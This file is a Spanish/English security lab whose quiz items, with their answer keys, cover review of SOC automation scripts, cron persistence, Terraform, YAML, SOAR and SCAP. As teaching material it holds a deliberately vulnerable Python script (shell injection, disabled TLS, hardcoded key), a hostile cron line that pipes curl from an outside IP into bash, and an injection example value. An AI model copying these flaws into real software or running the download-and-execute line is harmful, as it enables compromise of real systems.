// labs/lab-10-automation-scripts/lab.js — Automatización segura del SOC (3.6)
// Escenario y datos ficticios: empresa, hosts, IP de documentación (RFC 5737), claves y CVE de ejemplo.
LabEngine.init({
  id: "lab-10",
  title: "Lab 10 — Automate the SOC safely",
  subtitle_es: "Revisar scripts, tareas programadas, IaC, configuración, playbooks SOAR, contención automática, SCAP y priorización antes de ponerlos en producción",
  objectives: ["3.6"],
  minutes: 50,
  scenario:
    "<p><strong>Pacífico Retail Group</strong> (fictitious) runs 420 stores, a data center in Lima and workloads in AWS. Its eight-person SOC receives more alerts than it can triage, and most responses are still manual.</p>" +
    "<p>The CISO hired you as the <strong>security automation engineer</strong> and approved a 90-day plan: automate alert enrichment and phishing response with SOAR, put Terraform changes under policy, automate patching and compliance scanning, and enable auto-containment for ransomware. Nothing goes live until you have reviewed it.</p>",
  scenario_es:
    "<p>Pacífico Retail Group (ficticia): 420 tiendas, centro de datos en Lima y AWS. El SOC de ocho personas no da abasto y casi todo se hace a mano. Eres el ingeniero de automatización de seguridad y debes revisar cada pieza (scripts, cron, Terraform, configuración, SOAR, contención, SCAP y priorización) antes de que llegue a producción.</p>",
  skills: [
    "Detectar secretos incrustados, TLS desactivado e inyección de comandos en un script",
    "Responder a un secreto expuesto en Git y a una tarea cron desconocida",
    "Leer un `terraform plan` y bloquear los cambios peligrosos",
    "Detectar una trampa de tipos implícitos en YAML",
    "Ordenar un playbook SOAR de phishing y fijar umbrales de auto-containment",
    "Interpretar resultados XCCDF e identificar componentes SCAP",
    "Calcular la prioridad de remediación con CVSS, EPSS, KEV y contexto"
  ],
  steps: [
    /* 1 ------------------------------------------------------------ script */
    {
      title: "Review the vendor's enrichment script",
      body:
        "<p>A threat intelligence vendor supplied a sample script that the SOAR platform will call for every alert. The <code>src_ip</code> value is copied from the SIEM alert. The script will run on a shared automation server.</p>",
      body_es: "<p>El proveedor de threat intelligence entregó un script de ejemplo que el SOAR ejecutará para cada alerta. El campo <code>src_ip</code> sale de la alerta del SIEM.</p>",
      artifact: {
        title: "ti_enrich.py (vendor sample)",
        lang: "python",
        content:
`import logging
import subprocess

import requests

API_KEY = "tiapi_EXAMPLE_7f3c9a2e41"          # TODO: move later
TI_URL = "https://ti.vendor.example/v1/lookup"
logging.basicConfig(filename="/var/log/soc/enrich.log", level=logging.DEBUG)


def enrich(alert):
    ip = alert["src_ip"]                       # taken from the SIEM alert
    r = requests.get(TI_URL + "?ip=" + ip,
                     headers={"X-API-Key": API_KEY},
                     verify=False)             # vendor certificate error in the lab
    logging.debug("request headers: %s", r.request.headers)
    whois = subprocess.run("whois " + ip, shell=True,
                           capture_output=True, text=True).stdout
    return {"ti": r.json(), "whois": whois}`
      },
      task: {
        type: "multi",
        stem: "Which of the following changes are required before the script is approved for production?",
        stem_es: "¿Qué cambios son imprescindibles antes de aprobar el script para producción?",
        choices: [
          "Retrieve the API key at runtime from the secrets manager instead of the source code",
          "Remove verify=False and trust the vendor's certificate chain through a proper CA bundle",
          "Call whois with an argument list and no shell, after validating src_ip as an IP address",
          "Wrap the request in a loop that retries forever until the vendor API answers",
          "Rename the API_KEY variable so that secret scanners stop flagging the file",
          "Run the script as root so that it can always write to /var/log/soc"
        ],
        answer: [0, 1, 2],
        rationale: [
          "La clave en el código acaba en el repositorio, en las copias y en los logs. Se obtiene en tiempo de ejecución del gestor de secretos con la identidad del servidor.",
          "`verify=False` acepta cualquier certificado: un atacante en medio robaría la clave. Si la CA del proveedor no está en el almacén del sistema, se configura su bundle; no se desactiva la verificación.",
          "`src_ip` viene de una alerta, así que lo controla el atacante: con `shell=True`, un valor como `1.2.3.4; curl ... | sh` ejecuta comandos. Lista de argumentos y `ipaddress.ip_address()` lo evitan.",
          "Reintentar sin fin y sin timeout bloquea el job y martillea la API; lo correcto es un `timeout` y reintentos limitados con backoff.",
          "Cambiar el nombre solo engaña al escáner: el secreto sigue en el código.",
          "Root no es necesario para escribir un log; viola el mínimo privilegio y agrava cualquier inyección."
        ],
        hint: "Busca las tres familias de error de la teoría: secretos, TLS y comandos construidos con datos externos.",
        explanation: "Los tres errores clásicos: **hardcoded credentials**, **TLS verification disabled** y **command injection** con `shell=True`. Hay dos más que el debrief comenta: falta `timeout` y la línea DEBUG escribe la clave en el log."
      },
      debrief:
        "<p>Mira la línea <code>logging.debug(\"request headers: ...\")</code>: vuelca las cabeceras, <strong>incluida la API key</strong>, en un log que leen otras personas y que probablemente se reenvía al SIEM. Elimínala o filtra las cabeceras sensibles. Y añade <code>timeout=</code> a la llamada: <code>requests</code> no tiene timeout por defecto. Un script de un proveedor se revisa como código propio: pasa por el mismo pipeline (SAST, secret scanning, revisión por pares).</p>"
    },
    /* 2 ---------------------------------------------------- secreto en Git */
    {
      title: "The key is already in Git history",
      body:
        "<p>The secret scanner in CI flagged the repository. The commit is three weeks old, and the repository is mirrored to a contractor's CI service.</p>",
      body_es: "<p>El escáner de secretos encontró la clave en un commit de hace tres semanas; el repositorio se replica en el CI de un contratista.</p>",
      artifact: {
        title: "gitleaks detect --source . --log-opts=\"--all\"",
        lang: "text",
        content:
`Finding:     API_KEY = "tiapi_EXAMPLE_7f3c9a2e41"
Secret:      tiapi_EXAMPLE_7f3c9a2e41
RuleID:      generic-api-key
File:        ti_enrich.py
Line:        6
Commit:      4be1c07
Author:      j.quispe
Date:        2026-11-09T14:22:51Z

1 leak found`
      },
      task: {
        type: "single",
        stem: "What should the engineer do FIRST?",
        stem_es: "¿Qué debe hacer PRIMERO el ingeniero?",
        choices: [
          "Rewrite the Git history to remove commit 4be1c07 and force-push every branch",
          "Revoke the exposed key with the vendor and issue a new one stored in the secrets manager",
          "Add ti_enrich.py to .gitignore so that the file is no longer tracked by Git",
          "Encode the key in Base64 in the next commit so that the scanner stops matching it"
        ],
        answer: 1,
        rationale: [
          "Limpiar el historial es útil después, pero el secreto ya está en los clones y en el CI del contratista: reescribir no lo «des-expone».",
          "Un secreto expuesto se considera comprometido: lo primero es **revocarlo y rotarlo**, y la nueva clave vive solo en el gestor de secretos. Después se revisa su uso en los logs del proveedor y se limpia el historial.",
          "`.gitignore` solo afecta a archivos no rastreados; no borra nada del historial ni invalida la clave.",
          "Base64 es reversible: el secreto seguiría expuesto, solo que mejor escondido del escáner."
        ],
        hint: "¿Qué acción deja inútil la copia que ya tiene cualquiera que clonó el repositorio?",
        explanation: "Ante **hardcoded credentials** expuestas: **revoke and rotate** primero; luego revisar el uso, purgar el historial y dejar el secret scanning como puerta obligatoria del pipeline."
      },
      debrief:
        "<p>Orden profesional: 1) revocar y rotar; 2) revisar en los logs del proveedor si la clave se usó desde IP desconocidas; 3) purgar el historial (por ejemplo, con <code>git filter-repo</code>) y pedir a los clones que se rehagan; 4) bloquear futuros commits con secret scanning en pre-commit y en CI.</p>"
    },
    /* 3 --------------------------------------------------------- crontab */
    {
      title: "An unknown cron job on a web server",
      body:
        "<p>The weekly comparison of scheduled jobs against the baseline flagged <code>web03</code>, a public-facing web server. You connect and collect the following.</p>",
      body_es: "<p>La comparación semanal de tareas programadas con la línea base señaló el servidor web público <code>web03</code>.</p>",
      artifact: {
        title: "web03 — triage commands",
        lang: "text",
        content:
`web03:~$ sudo crontab -l -u www-data
# m h dom mon dow command
*/5 * * * * curl -fsSL http://203.0.113.45/u.sh | bash >/dev/null 2>&1

web03:~$ sudo ls -l --time-style=long-iso /var/spool/cron/crontabs/
-rw------- 1 www-data crontab 112 2026-11-28 03:41 www-data

web03:~$ grep -c www-data /opt/baseline/cron-inventory.txt
0

web03:~$ sudo ss -tnp | grep 203.0.113.45
ESTAB 0 0 10.20.4.13:51844 203.0.113.45:80 users:(("curl",pid=48122,fd=3))`
      },
      task: {
        type: "single",
        stem: "What should the engineer do FIRST?",
        stem_es: "¿Qué debe hacer PRIMERO el ingeniero?",
        choices: [
          "Delete the crontab entry and kill the curl process to stop the activity immediately",
          "Preserve the crontab, the script and process details, isolate web03 through the EDR and open an incident",
          "Add the entry to the cron baseline, because it runs under the low-privilege www-data account",
          "Block 203.0.113.45 on the perimeter firewall and close the finding as resolved"
        ],
        answer: 1,
        rationale: [
          "Borrar y matar el proceso destruye evidencia (qué descargaba, desde cuándo) y no responde a cómo entró el atacante; puede haber más persistencias.",
          "Es un caso claro de **persistencia** (T1053.003): descarga y ejecuta código remoto cada 5 minutos. Se preserva la evidencia, se contiene con un aislamiento reversible que conserva memoria y disco, y se abre un incidente para investigar el origen y el alcance.",
          "Que corra como `www-data` no lo hace legítimo: indica más bien que comprometieron la aplicación web. Un job fuera del inventario es un hallazgo a investigar.",
          "Bloquear una IP es útil como contención parcial, pero el atacante cambiará de servidor y la intrusión original sigue sin investigar: no es un cierre."
        ],
        hint: "Fíjate en qué hace la línea (curl | bash), en qué usuario la tiene y en que la conexión está activa ahora mismo.",
        explanation: "Una **tarea programada desconocida** es un hallazgo; esta, además, es persistencia activa. Primero **preserve evidence + contain**, después investiga y erradica. Pistas: *not in the baseline* + *curl ... | bash* + conexión establecida."
      },
      debrief:
        "<p>El crontab de <code>www-data</code> se creó el 28-nov a las 03:41: busca en los logs del servidor web peticiones extrañas en torno a esa hora (subidas de archivos, RCE en un plugin). Caza el mismo indicador (<code>203.0.113.45</code>, el hash de <code>u.sh</code>) en toda la flota con el EDR, y reconstruye el servidor desde una imagen limpia en lugar de «limpiarlo».</p>"
    },
    /* 4 -------------------------------------------------- tarea Windows */
    {
      title: "Hunt for the same persistence on Windows",
      body:
        "<p>The incident lead asks you to check the Windows servers for scheduled tasks created in the last seven days. Advanced audit policy <em>Audit Other Object Access Events</em> is enabled on all of them.</p>",
      body_es: "<p>Hay que buscar tareas programadas creadas en los últimos 7 días en los servidores Windows; la auditoría de «Other Object Access Events» está activa.</p>",
      artifact: {
        title: "hunt-tasks.ps1 (incomplete)",
        lang: "powershell",
        content:
`# Scheduled tasks created in the last 7 days
Get-WinEvent -FilterHashtable @{
    LogName   = 'Security'
    Id        = ????
    StartTime = (Get-Date).AddDays(-7)
} -ErrorAction Stop | Select-Object TimeCreated, MachineName, Message`
      },
      task: {
        type: "input",
        stem: "Which Security event ID records that a scheduled task was created?",
        stem_es: "¿Qué ID de evento del log Security registra la creación de una tarea programada?",
        accept: ["4698"],
        normalize: "number",
        tolerance: 0,
        placeholder: "Event ID",
        hint: "Está en la familia 4698-4702 (crear, borrar, habilitar, deshabilitar y actualizar tareas).",
        explanation: "**4698** = *A scheduled task was created* (4699 borrada, 4700 habilitada, 4701 deshabilitada, 4702 actualizada). Requiere la subcategoría de auditoría *Other Object Access Events*. En el log `Microsoft-Windows-TaskScheduler/Operational`, el evento 106 indica una tarea registrada."
      },
      debrief:
        "<p>Para que esta caza sea automática, crea una regla en el SIEM sobre el evento 4698 que excluya las tareas de tu software de gestión conocido y alerte del resto, sobre todo si la acción contiene <code>powershell -enc</code>, <code>cmd /c</code> o rutas en carpetas temporales.</p>"
    },
    /* 5 ----------------------------------------------------- terraform */
    {
      title: "Review a Terraform plan before approval",
      body:
        "<p>A pull request titled <em>\"Enable encryption on orders DB, add admin SSH rule, tag cleanup\"</em> needs your approval. The pipeline attached the saved plan.</p>",
      body_es: "<p>Un pull request pide tu aprobación; el pipeline adjunta el plan guardado.</p>",
      artifact: {
        title: "terraform show tfplan",
        lang: "text",
        content:
`Terraform will perform the following actions:

  # aws_db_instance.orders must be replaced
-/+ resource "aws_db_instance" "orders" {
      ~ id                = "db-EXAMPLE123" -> (known after apply)
      ~ storage_encrypted = false -> true # forces replacement
        # (38 unchanged attributes hidden)
    }

  # aws_instance.web[0] will be updated in-place
  ~ resource "aws_instance" "web" {
      ~ tags = {
          ~ "Owner" = "ops" -> "platform"
        }
        # (30 unchanged attributes hidden)
    }

  # aws_s3_bucket_versioning.logs will be created
  + resource "aws_s3_bucket_versioning" "logs" {
      + bucket = "pacifico-soc-logs"
      + versioning_configuration {
          + status = "Enabled"
        }
    }

  # aws_security_group_rule.admin_ssh will be created
  + resource "aws_security_group_rule" "admin_ssh" {
      + cidr_blocks       = ["0.0.0.0/0"]
      + from_port         = 22
      + protocol          = "tcp"
      + security_group_id = "sg-0EXAMPLE"
      + to_port           = 22
      + type              = "ingress"
    }

Plan: 3 to add, 1 to change, 1 to destroy.`
      },
      task: {
        type: "multi",
        stem: "Which of the following changes must be fixed or redesigned before the plan is approved?",
        stem_es: "¿Qué cambios deben corregirse o rediseñarse antes de aprobar el plan?",
        choices: [
          "The replacement of the orders database triggered by enabling storage encryption",
          "The new ingress rule that opens SSH on port 22 to 0.0.0.0/0",
          "The in-place change of the Owner tag on the web instance",
          "The new versioning configuration on the SOC log bucket",
          "The fact that the plan was saved to a file before it was reviewed"
        ],
        answer: [0, 1],
        rationale: [
          "`-/+` y *forces replacement*: Terraform destruirá la base de datos y creará otra vacía. Activar el cifrado exige una migración planificada (snapshot cifrado, restauración y cambio de endpoint).",
          "SSH abierto a todo Internet es la mala configuración clásica (la que detecta CKV_AWS_24). El acceso administrativo va por bastión, VPN/ZTNA o Session Manager, con CIDR acotados.",
          "Un cambio de etiqueta en sitio (`~`) no tiene impacto de seguridad ni de disponibilidad.",
          "Activar el versionado del bucket de logs mejora la resiliencia y la protección de la evidencia.",
          "Guardar el plan es la buena práctica: `terraform apply tfplan` aplica exactamente lo que se revisó."
        ],
        hint: "Lee los símbolos: `-/+` significa destruir y recrear; luego busca qué queda expuesto a Internet.",
        explanation: "Revisar un plan es leer **qué se destruye** (`-/+`, *must be replaced*) y **qué se expone** (`0.0.0.0/0`). La revisión humana del plan guardado + **policy as code** en el pipeline evitan que ambos lleguen a producción."
      },
      debrief:
        "<p>Para que no dependa de la vista del revisor: convierte el plan a JSON (<code>terraform show -json tfplan</code>) y evalúalo con <strong>policy as code</strong> (Conftest/OPA, Sentinel) con dos reglas: ningún <code>ingress</code> desde <code>0.0.0.0/0</code> a puertos administrativos y ningún <code>delete</code> sobre recursos marcados como críticos. Y añade <code>lifecycle { prevent_destroy = true }</code> a la base de datos de pedidos.</p>"
    },
    /* 6 ------------------------------------------------------------ YAML */
    {
      title: "A patch policy that does not do what it says",
      body:
        "<p>The patch orchestrator reads a YAML policy per ring. After the pilot ring was configured, the compliance dashboard shows hundreds of endpoints with old agents marked as compliant.</p>",
      body_es: "<p>El orquestador de parches lee una política YAML por anillo; tras configurar el piloto, cientos de equipos con agentes antiguos salen como conformes.</p>",
      artifact: [
        {
          title: "rings/pilot.yaml",
          lang: "yaml",
          content:
`# ring policy consumed by the patch orchestrator
ring: pilot
min_agent_version: 1.10
maintenance_window: "Sun 02:00-05:00"
auto_reboot: true
excluded_hosts:
  - db-prod-01
  - db-prod-02`
        },
        {
          title: "orchestrator.log",
          lang: "text",
          content:
`2026-11-30T02:00:03Z INFO  loaded policy rings/pilot.yaml: {'ring': 'pilot', 'min_agent_version': 1.1, 'maintenance_window': 'Sun 02:00-05:00', 'auto_reboot': True, 'excluded_hosts': ['db-prod-01', 'db-prod-02']}
2026-11-30T02:00:04Z INFO  agent check: 214 endpoints with agent 1.2-1.9 meet min_agent_version`
        }
      ],
      task: {
        type: "single",
        stem: "What is the root cause, and which fix is BEST?",
        stem_es: "¿Cuál es la causa raíz y qué corrección es la MEJOR?",
        choices: [
          "YAML parsed 1.10 as the number 1.1; quote the version and validate the file against a schema that requires a string",
          "The safe loader dropped the version; load the file with the full YAML loader so that the original type is kept",
          "JSON would keep the version intact; convert the file to JSON and keep the comments that explain each setting",
          "The excluded_hosts list broke the parser; re-indent the list with tab characters so that it is read as a block"
        ],
        answer: 0,
        rationale: [
          "Sin comillas, `1.10` es un número decimal y vale `1.1` (el log lo muestra). Entre comillas es el texto `\"1.10\"`, que el orquestador compara como versión; un esquema que exija string detecta el error en el pipeline. TOML, con tipos explícitos, sería otra buena opción.",
          "El cargador completo resuelve los tipos igual y, además, permite construir objetos arbitrarios: es menos seguro y no arregla nada.",
          "En JSON, `1.10` sin comillas también sería un número, y el JSON estándar no admite comentarios.",
          "YAML prohíbe los tabuladores en la indentación: el archivo dejaría de cargarse. La lista estaba bien."
        ],
        hint: "Compara el valor del archivo con el que aparece en el log del orquestador.",
        explanation: "**Implicit typing** de YAML: los valores que parecen números o booleanos se convierten solos (`1.10` → `1.1`, `NO` → `false` en YAML 1.1). Entrecomilla versiones, códigos y puertos y valida con un esquema. Pista: el log muestra `1.1`, no `'1.10'`."
      },
      debrief:
        "<p>Un fallo de formato es un fallo de control: la política exigía la versión 1.10 y en la práctica aceptaba cualquier agente desde la 1.1. Añade al pipeline de configuración un validador de esquema (JSON Schema también sirve para YAML) y una prueba que compruebe los valores <em>cargados</em>, no solo que el archivo «parsea».</p>"
    },
    /* 7 --------------------------------------------------------- SOAR */
    {
      title: "Build the phishing playbook",
      body:
        "<p>The SOC handles about 120 user-reported emails a day. You are designing the SOAR playbook that will replace the manual process. High-impact actions on VIP accounts must be approved by a SOC lead.</p>",
      body_es: "<p>Unos 120 emails reportados al día. Diseñas el playbook de SOAR; las acciones de alto impacto sobre cuentas VIP requieren aprobación.</p>",
      task: {
        type: "order",
        stem: "Place the playbook stages in the correct order.",
        stem_es: "Ordena las etapas del playbook.",
        items: [
          "Ingest the reported email and open a case in the SOAR platform",
          "Parse headers, URLs and attachment hashes, defanging every link",
          "Enrich the indicators with reputation, sandbox and SPF/DKIM/DMARC results",
          "Score the message and close benign reports with feedback to the user",
          "Search all mailboxes for the same message and identify who clicked",
          "Request approval where required, then purge the message and reset affected credentials",
          "Notify stakeholders, document the case and tune the detection rules"
        ],
        hint: "No se puede decidir sin contexto, ni contener sin saber el alcance.",
        explanation: "Trigger → parse → **enrich** → decide (los benignos se cierran) → scope → contain con **human-in-the-loop** donde toca → notify, document y lessons learned. Cada etapa escribe en el **case management**."
      },
      debrief:
        "<p>Dos detalles que suben la nota en una PBQ: los indicadores se <strong>desactivan</strong> (<em>defang</em>) antes de mostrarlos para que nadie haga clic, y los adjuntos solo se abren en el sandbox. El email lo controla el atacante: ningún campo se concatena a un comando ni a una consulta sin validar.</p>"
    },
    /* 8 --------------------------------------------- auto-containment */
    {
      title: "Decide the auto-containment thresholds",
      body:
        "<p>The CISO wants machine-speed response to ransomware, but last year a faulty signature at another company isolated half of its fleet. You pull 30 days of detection data to decide what can be automated.</p>",
      body_es: "<p>Con los datos de 30 días de detecciones decides qué se puede contener automáticamente sin provocar una caída masiva.</p>",
      artifact: {
        title: "SOC metrics — last 30 days",
        lang: "text",
        content:
`Rule                                  Alerts  Confirmed TP  Assets involved
EDR-RANSOM-BEHAVIOR (high)                14            13  workstations 12, file servers 2
EDR-RANSOM-BEHAVIOR + decoy file hit       6             6  workstations 6
EDR-SUSPICIOUS-POWERSHELL (medium)       420            31  all tiers, incl. 3 domain controllers
IDP-IMPOSSIBLE-TRAVEL (medium)            96            12  users, incl. 9 VIP accounts`
      },
      task: {
        type: "single",
        stem: "Which auto-containment configuration should the engineer enable?",
        stem_es: "¿Qué configuración de contención automática debe activar el ingeniero?",
        choices: [
          "Auto-isolate workstations when ransomware behavior is corroborated by a decoy file hit, with an hourly cap and approval for servers",
          "Auto-isolate any host on EDR-SUSPICIOUS-POWERSHELL, because it is the rule that produces the most true positives",
          "Auto-disable every account flagged by IDP-IMPOSSIBLE-TRAVEL, including VIP accounts, without waiting for approval",
          "Auto-reimage the file servers on EDR-RANSOM-BEHAVIOR so that business service is restored as fast as possible"
        ],
        answer: 0,
        rationale: [
          "La combinación corroborada tiene 6 de 6 verdaderos positivos y afecta a activos de bajo impacto: es candidata a automatizar, con un **circuit breaker** por hora y **human-in-the-loop** para servidores.",
          "31 de 420 es una precisión del 7 %: aislaría unos 390 equipos por error al mes, incluidos controladores de dominio.",
          "12 de 96 es una precisión baja, y deshabilitar cuentas VIP sin aprobación es justo la acción de alto impacto que requiere a una persona.",
          "Reinstalar es irreversible, destruye la evidencia y ante un falso positivo convierte una alerta en una caída."
        ],
        hint: "Calcula la precisión de cada regla (TP / alertas) y mira qué tipo de activo afectaría.",
        explanation: "**Auto-containment** donde la precisión es alta, la acción reversible y el activo de bajo impacto; aprobación humana, límites de volumen y kill switch para todo lo demás."
      },
      debrief:
        "<p>Antes de activarlo, déjalo dos semanas en <strong>modo simulación</strong> (registra lo que habría hecho) y define el TTL: cada aislamiento automático lo revisa un analista en menos de una hora. La regla de PowerShell sigue siendo valiosa, pero para <em>enriquecer</em> y priorizar, no para contener.</p>"
    },
    /* 9 ------------------------------------------------------- XCCDF */
    {
      title: "Interpret the compliance scan",
      body:
        "<p>OpenSCAP now runs nightly on the Linux fleet with the CIS Level 1 server profile. This is the output for <code>app07</code>.</p>",
      body_es: "<p>OpenSCAP se ejecuta cada noche con el perfil CIS Level 1; esta es la salida de <code>app07</code>.</p>",
      artifact: [
        {
          title: "oscap xccdf eval (excerpt)",
          lang: "text",
          content:
`$ sudo oscap xccdf eval --profile xccdf_org.ssgproject.content_profile_cis_server_l1 \\
    --results results.xml --report report.html ssg-rhel9-ds.xml
Title   Disable SSH Root Login
Rule    xccdf_org.ssgproject.content_rule_sshd_disable_root_login
Result  fail

Title   Ensure rsyncd service is disabled
Rule    xccdf_org.ssgproject.content_rule_service_rsyncd_disabled
Result  notapplicable

Title   Review off-site backup storage (manual)
Rule    xccdf_org.example.content_rule_offsite_backup_review
Result  notchecked
$ echo $?
2`
        },
        {
          title: "results.xml (excerpt)",
          lang: "xml",
          content:
`<rule-result idref="xccdf_org.ssgproject.content_rule_sshd_disable_root_login" severity="medium" weight="1.000000">
  <result>fail</result>
  <check system="http://oval.mitre.org/XMLSchema/oval-definitions-5">
    <check-content-ref name="oval:ssg-sshd_disable_root_login:def:1" href="#oval0"/>
  </check>
</rule-result>
<score system="urn:xccdf:scoring:default" maximum="100.000000">78.500000</score>`
        }
      ],
      task: {
        type: "single",
        stem: "Which statement correctly interprets these results?",
        stem_es: "¿Qué afirmación interpreta correctamente estos resultados?",
        choices: [
          "The notapplicable result means the rsyncd check failed and must be remediated first",
          "Exit code 2 means the scanner crashed, so none of the results can be trusted",
          "SSH root login is permitted on app07; remediate it and rescan to verify the fix",
          "The notchecked rule passed, because no automated test reported a failure for it"
        ],
        answer: 2,
        rationale: [
          "`notapplicable` significa que la regla no aplica a esta plataforma (por ejemplo, rsync no está instalado): no hay nada que remediar.",
          "En `oscap`, 2 indica que al menos una regla dio `fail` o `unknown`; un error de ejecución devuelve 1. Es un código útil para que el pipeline marque el host como no conforme.",
          "La regla falló según la definición OVAL citada: `PermitRootLogin` no está en `no`. Se remedia (con la gestión de configuración o el fix generado) y un nuevo escaneo verifica el cierre.",
          "`notchecked` significa que no hay comprobación automatizada: requiere revisión manual. No es un `pass`."
        ],
        hint: "Repasa los valores de resultado de XCCDF y los códigos de salida de oscap en la teoría.",
        explanation: "**XCCDF** da un resultado por regla y una puntuación; la prueba técnica es **OVAL**. Solo `fail` exige remediar aquí; `notapplicable` y `notchecked` no son ni fallos ni aprobados."
      },
      debrief:
        "<p>Para cerrar el ciclo automáticamente: genera la remediación con <code>oscap xccdf generate fix --fix-type ansible</code>, revísala, aplícala por anillos y deja que el escaneo de la noche siguiente cierre el ticket. La regla manual se asigna a su responsable con una fecha de revisión.</p>"
    },
    /* 10 ------------------------------------------------------- SCAP match */
    {
      title: "Identify the SCAP components in the report",
      body:
        "<p>An auditor reading the exported report asks what each identifier is. You map them for her.</p>",
      body_es: "<p>Una auditora pregunta qué es cada identificador del informe exportado.</p>",
      task: {
        type: "match",
        stem: "Match each string from the scan report to the SCAP component it belongs to.",
        stem_es: "Empareja cada cadena del informe con el componente SCAP al que pertenece.",
        pairs: [
          ["cpe:2.3:o:example:linux:9:*:*:*:*:*:*:*", "CPE"],
          ["xccdf_org.ssgproject.content_rule_sshd_disable_root_login", "XCCDF"],
          ["oval:ssg-sshd_disable_root_login:def:1", "OVAL"],
          ["CVE-AAAA-NNNNN, cited in the vendor's security advisory", "CVE"],
          ["AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H", "CVSS"]
        ],
        extra: ["EPSS"],
        hint: "Uno nombra plataformas, otro reglas de un benchmark, otro pruebas técnicas, otro vulnerabilidades y otro es un vector de puntuación.",
        explanation: "**CPE** nombra la plataforma (`o` = sistema operativo); el ID de regla pertenece al benchmark **XCCDF**; `oval:...:def:1` es una definición **OVAL**; **CVE** identifica la vulnerabilidad y el vector `AV:N/...` es de **CVSS**. **EPSS** no forma parte de SCAP."
      },
      debrief:
        "<p>El vector de ejemplo (<code>AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H</code>) describe algo explotable por red, sin complejidad, sin privilegios ni interacción y con impacto alto en C, I y A: en CVSS v3.1 da 9.8. Pero recuerda: la gravedad no es la prioridad. Eso es el siguiente paso.</p>"
    },
    /* 11 ------------------------------------------------ priorización */
    {
      title: "Prioritize the remediation queue",
      body:
        "<p>The vulnerability management policy turns each finding into a score so that the workflow can open tickets in order. All data below is fictitious.</p>",
      body_es: "<p>La política convierte cada hallazgo en una puntuación para abrir los tickets en orden. Datos ficticios.</p>",
      artifact: [
        {
          title: "Policy VM-03 — priority score",
          lang: "text",
          content:
`score = CVSS base score
      + 3  if the CVE is in the CISA KEV catalog
      + 2  if EPSS >= 0.50
      + 2  if the asset is internet-facing
      + 2  if the asset is a crown jewel   (+1 standard, +0 lab)`
        },
        {
          title: "Open findings (export from the scanner)",
          lang: "text",
          content:
`ID        CVSS  EPSS  KEV  Asset                        Exposure   Tier
VULN-101  9.8   0.03  no   test-app-02 (synthetic data) internal   lab
VULN-102  7.5   0.91  yes  vpn-gw-01 (remote access)    internet   crown jewel
VULN-103  8.8   0.62  no   hr-portal-01                 internal   standard
VULN-104  6.5   0.12  yes  erp-db-01                    internal   crown jewel`
        }
      ],
      task: {
        type: "input",
        stem: "What is the score of the finding that should be remediated FIRST?",
        stem_es: "¿Qué puntuación tiene el hallazgo que debe remediarse PRIMERO?",
        accept: ["16.5", "16,5"],
        normalize: "number",
        tolerance: 0.01,
        placeholder: "p. ej. 12.3",
        hint: "Calcula los cuatro: no te quedes con el CVSS más alto.",
        explanation: "VULN-101 = 9.8 + 0 = **9.8**; VULN-102 = 7.5 + 3 + 2 + 2 + 2 = **16.5**; VULN-103 = 8.8 + 2 + 1 = **11.8**; VULN-104 = 6.5 + 3 + 2 = **11.5**. Va primero la VPN expuesta del catálogo KEV, aunque dos hallazgos tengan un CVSS mayor."
      },
      debrief:
        "<p>La fórmula es un ejemplo, pero la lógica es la del examen: <strong>KEV + expuesto + activo crítico</strong> antes que el CVSS más alto. El 9.8 del servidor de pruebas aislado va al ciclo normal. Con el workflow automatizado, cada puntuación abre un ticket al dueño del activo con su SLA y el reescaneo lo cierra.</p>"
    }
  ],
  takeaways: [
    "Un script de automatización es una identidad privilegiada: secretos en un vault, TLS verificado, sin `shell=True` con datos externos y con mínimo privilegio.",
    "Un secreto expuesto se **revoca y se rota** antes de limpiar el historial.",
    "Una tarea programada desconocida es un hallazgo: preservar, contener, investigar y buscarla en toda la flota (evento 4698 en Windows).",
    "En un `terraform plan`, busca `-/+` (destruir y recrear) y `0.0.0.0/0`; refuérzalo con policy as code.",
    "YAML convierte solo lo que parece número o booleano: entrecomilla y valida con esquema.",
    "Auto-containment solo donde la precisión es alta, la acción reversible y el activo de bajo impacto; aprobación humana para lo crítico.",
    "XCCDF dice qué se exige, OVAL cómo se comprueba, CPE a qué aplica, CVE qué vulnerabilidad es y CVSS cuán grave; la prioridad la deciden KEV, EPSS y el contexto."
  ],
  theory: [
    { label: "Semana 09 — Scripting: PowerShell, Bash y Python", href: "../../semana-09-eng-automation/teoria.html#scripting" },
    { label: "Semana 09 — Cron, scheduled tasks y event-based triggers", href: "../../semana-09-eng-automation/teoria.html#programacion" },
    { label: "Semana 09 — Infrastructure as code", href: "../../semana-09-eng-automation/teoria.html#iac" },
    { label: "Semana 09 — Configuration files", href: "../../semana-09-eng-automation/teoria.html#config-files" },
    { label: "Semana 09 — Auto-containment y SOAR", href: "../../semana-09-eng-automation/teoria.html#auto-containment" },
    { label: "Semana 09 — Vulnerability scanning y SCAP", href: "../../semana-09-eng-automation/teoria.html#vuln-scanning" }
  ]
});
